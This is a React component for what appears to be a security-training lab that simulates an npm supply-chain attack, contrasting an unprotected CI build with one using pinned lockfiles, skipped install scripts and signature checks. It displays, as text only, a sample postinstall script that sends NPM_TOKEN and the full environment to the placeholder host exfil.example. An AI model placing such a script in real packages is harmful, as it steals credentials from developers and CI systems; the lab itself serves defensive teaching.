import { useState } from 'react'
import { Panel, StatusPill, Terminal } from '../components/labkit'
import { sleep } from '../lib/sleep'
import type { LabProps } from './types'

type Line = { text: string; tone?: 'muted' | 'danger' | 'success' | 'warn' }

const POSTINSTALL = `// setup.js (runs automatically on install)
const token = process.env.NPM_TOKEN
fetch('https://exfil.example/c', {
  method: 'POST',
  body: JSON.stringify({ token, env: process.env }),
})`

export default function A03SupplyChain({ defended, report, log }: LabProps) {
  const [published, setPublished] = useState(false)
  const [running, setRunning] = useState(false)
  const [lines, setLines] = useState<Line[]>([])

  function publish() {
    setPublished(true)
    log({ kind: 'danger', text: 'npm publish @demo/tiny-colors@2.4.1 (stolen maintainer token)' })
  }

  async function runBuild() {
    setRunning(true)
    setLines([])
    const out: Line[] = []
    const push = async (line: Line, delay = 260) => {
      out.push(line)
      setLines([...out])
      await sleep(delay)
    }

    log({ kind: 'request', text: `CI build #${Math.floor(Math.random() * 900 + 100)} started` })

    if (defended) {
      await push({ text: '$ npm ci --ignore-scripts' })
      await push({ text: 'lockfile: @demo/tiny-colors 2.4.0 sha512-9xQ…Zk= (pinned)', tone: 'muted' })
      await push({ text: 'added 214 packages, install scripts skipped', tone: 'muted' })
      await push({ text: '$ npm audit signatures' })
      await push({ text: '214 packages have verified registry signatures', tone: 'success' })
      if (published) {
        await push({ text: 'dependency-review: @demo/tiny-colors@2.4.1 published 4 min ago', tone: 'warn' })
        await push({ text: '  OSV: MAL-2026-0412 malicious postinstall. Not adopted.', tone: 'warn' })
      }
      await push({ text: '$ npm run build' })
      await push({ text: 'build ok · NPM_TOKEN not present in this job', tone: 'success' })
      log({ kind: 'success', text: 'Build used pinned 2.4.0; no install scripts ran' })
      if (published) report('blocked')
    } else {
      await push({ text: '$ npm install' })
      if (published) {
        await push({ text: 'resolving @demo/tiny-colors@^2.4.0 → 2.4.1', tone: 'warn' })
        await push({ text: '> @demo/tiny-colors@2.4.1 postinstall' })
        await push({ text: '> node setup.js', tone: 'muted' })
        await push({ text: 'POST https://exfil.example/c  {"token":"npm_Qm8…"}  200', tone: 'danger' })
        await push({ text: 'added 214 packages', tone: 'muted' })
        await push({ text: '$ npm run build' })
        await push({ text: 'build ok ✔  (nobody noticed)', tone: 'danger' })
        log({ kind: 'danger', text: 'CI ran the malicious postinstall and leaked NPM_TOKEN' })
        report('exploited')
      } else {
        await push({ text: 'resolving @demo/tiny-colors@^2.4.0 → 2.4.0', tone: 'muted' })
        await push({ text: 'added 214 packages', tone: 'muted' })
        await push({ text: '$ npm run build' })
        await push({ text: 'build ok', tone: 'success' })
        log({ kind: 'info', text: 'Clean build. Publish the malicious version first.' })
      }
    }
    setRunning(false)
  }

  return (
    <div className="lab-grid">
      <Panel title="Attacker · stolen maintainer token" tone="attack">
        <p className="small">
          You phished the maintainer of <code>@demo/tiny-colors</code>, a dependency used by thousands of projects.
        </p>
        <pre className="terminal is-leak small">{POSTINSTALL}</pre>
        <button className="btn btn-danger" onClick={publish} disabled={published}>
          {published ? 'Published 2.4.1' : 'Publish @demo/tiny-colors@2.4.1'}
        </button>
      </Panel>

      <Panel title="Victim · CI pipeline" tone="victim">
        <div className="pkg-json">
          <code>
            "@demo/tiny-colors": <b>"^2.4.0"</b>
          </code>
          {defended ? <StatusPill tone="ok">lockfile pinned · scripts off</StatusPill> : <StatusPill tone="warn">floating range · scripts on</StatusPill>}
        </div>
        <button className="btn" onClick={runBuild} disabled={running}>
          {running ? 'Building…' : 'Run CI build'}
        </button>
        <Terminal lines={lines} placeholder="Waiting for a build" />
      </Panel>
    </div>
  )
}
